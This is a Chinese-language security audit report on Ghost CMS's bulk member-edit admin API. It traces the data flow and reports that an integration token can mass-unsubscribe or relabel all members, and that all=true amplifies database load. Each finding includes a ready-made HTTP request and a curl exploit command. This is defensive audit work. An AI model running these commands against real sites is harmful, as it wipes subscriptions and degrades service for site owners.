# 接口审计报告

## 1. 审计入口
- 审计函数：`api.members.bulkEdit`
- 路由/URL：`PUT /ghost/api/admin/members/bulk`
- 文件位置：
  - [routes.js](/Users/lometsj/Documents/llm_tool/Ghost/ghost/core/core/server/web/api/endpoints/admin/routes.js):124
  - [members.js](/Users/lometsj/Documents/llm_tool/Ghost/ghost/core/core/server/api/endpoints/members.js):340
- 认证要求：`mw.authAdminApi`

## 2. 外部输入列表

| 输入点 | 参数名 | 来源位置 | 类型/格式 | 是否可控 | 备注 |
|---|---|---|---|---|---|
| 查询参数 | `all` | Query string | bool | 是 | 作用于全量 member |
| 查询参数 | `filter` | Query string | NQL string | 是 | 目标成员筛选条件 |
| 查询参数 | `search` | Query string | string | 是 | 搜索词 |
| 请求体 | `bulk.action` | JSON body | string | 是 | `unsubscribe/addLabel/removeLabel` |
| 请求体 | `bulk.newsletter` | JSON body | id/null | 是 | `unsubscribe` 时可选 |
| 请求体 | `bulk.meta.label.id` | JSON body | label id | 是 | add/removeLabel 使用 |
| 请求头 | `Authorization` | Header | `Ghost <jwt>` | 是 | integration token 可用 |

## 3. 数据流分析
1. 路由在 [routes.js](/Users/lometsj/Documents/llm_tool/Ghost/ghost/core/core/server/web/api/endpoints/admin/routes.js):124 注册：`router.put('/members/bulk', mw.authAdminApi, http(api.members.bulkEdit));`
2. `tokenPermissionCheck` 对 `members PUT` 放行 integration token。
3. 输入 serializer 在 [input/members.js](/Users/lometsj/Documents/llm_tool/Ghost/ghost/core/core/server/api/endpoints/utils/serializers/input/members.js):110，为 bulk 路径附加了 `subscribed -> newsletters.status` 的 filter 映射能力。
4. endpoint 在 [members.js](/Users/lometsj/Documents/llm_tool/Ghost/ghost/core/core/server/api/endpoints/members.js):340：
   - 允许 `all/filter/search`
   - 校验 action 属于 `unsubscribe/addLabel/removeLabel`
   - 调用 `membersService.api.members.bulkEdit(frame.data.bulk, frame.options)`
5. `memberRepository.bulkEdit()` 在 [member-repository.js](/Users/lometsj/Documents/llm_tool/Ghost/ghost/core/core/server/services/members/members-api/repositories/member-repository.js):851：
   - 若未给 `filter/search/all=true`，拒绝执行
   - 根据筛选条件查出所有 member IDs
   - `unsubscribe` 时批量删除 `members_newsletters`
   - `removeLabel` 时批量删除 `members_labels`
   - `addLabel` 时对每个 member 构造 relation 后批量写入
6. 输出 serializer 在 [output/members.js](/Users/lometsj/Documents/llm_tool/Ghost/ghost/core/core/server/api/endpoints/utils/serializers/output/members.js):111 返回成功/失败统计和错误详情。

## 4. 漏洞列表

### 漏洞 1: integration token 可对全站 member 执行批量退订或标签修改
- 结论：存在
- 漏洞等级：高
- 漏洞原理：
  `PUT /members/bulk` 是典型的高影响批量运维接口，但当前仍被纳入 integration token 的 `members PUT` allowlist。攻击者可通过 `all=true` 或宽筛选条件一次性影响大量 member 的 newsletter 订阅或标签体系。
- 漏洞触发数据流：
  `PUT /ghost/api/admin/members/bulk?all=true`
  -> `tokenPermissionCheck` 放行 `members PUT`
  -> `api.members.bulkEdit`
  -> `memberRepository.bulkEdit`
  -> 批量删除 `members_newsletters` 或修改 `members_labels`
- 漏洞触发 URL 参数构造：
```http
PUT /ghost/api/admin/members/bulk?all=true HTTP/1.1
Host: target
Authorization: Ghost INTEGRATION_TOKEN
Content-Type: application/json

{
  "bulk": {
    "action": "unsubscribe",
    "newsletter": null
  }
}
```
- 漏洞利用脚本或命令行：
```bash
curl -i -X PUT \
  -H 'Authorization: Ghost INTEGRATION_TOKEN' \
  -H 'Content-Type: application/json' \
  'https://target/ghost/api/admin/members/bulk?all=true' \
  --data '{"bulk":{"action":"unsubscribe","newsletter":null}}'
```
- 影响：
  可导致全站 newsletter 订阅关系被批量清空，或者标签体系被大规模污染。
- 利用前提：
  需要有效 integration token。
- 现有防护：
  要求提供 `filter/search/all=true`，避免无条件误触发。
- 绕过/失败原因分析：
  这个保护是“防误操作”，不是“防恶意调用”。

### 漏洞 2: `all=true` + 宽过滤会放大 DoS 和业务破坏面
- 结论：存在
- 漏洞等级：中高
- 漏洞原理：
  bulkEdit 会先查出所有匹配 member IDs，再批量对关系表做删除或插入。对大站点而言，`all=true` 或极宽 filter 会让单次请求触发大量数据库操作，可被用作高成本业务 DoS 或大规模破坏。
- 漏洞触发数据流：
  `all=true` 或宽 `filter/search`
  -> `_Member.getFilteredCollectionQuery(...).select('members.id').distinct()`
  -> 构造大规模 `memberIds`
  -> `bulkDestroy/bulkAdd`
- 漏洞触发 URL 参数构造：
```http
PUT /ghost/api/admin/members/bulk?all=true HTTP/1.1
Host: target
Authorization: Ghost TOKEN
Content-Type: application/json

{
  "bulk": {
    "action": "addLabel",
    "meta": {
      "label": {
        "id": "64f0label0123456789abcde"
      }
    }
  }
}
```
- 漏洞利用脚本或命令行：
```bash
curl -i -X PUT \
  -H 'Authorization: Ghost TOKEN' \
  -H 'Content-Type: application/json' \
  'https://target/ghost/api/admin/members/bulk?all=true' \
  --data '{"bulk":{"action":"addLabel","meta":{"label":{"id":"64f0label0123456789abcde"}}}}'
```
- 影响：
  可造成数据库压力升高、长事务、批量关系污染和较难回滚的业务错误。
- 利用前提：
  目标站点 member 规模较大。
- 现有防护：
  action 范围被限制为 3 种。
- 绕过/失败原因分析：
  action 受限并不降低批量操作的资源消耗和破坏半径。

## 5. 待验证点
- `bulkAdd` 对重复标签关系是否完全幂等。
- 该接口是否有更上层限流或审计告警。

## 6. 结论
这是一个高价值批量操作接口。主要问题是 integration token 可达，以及 `all=true` 让单次请求的破坏半径和资源消耗都非常大。
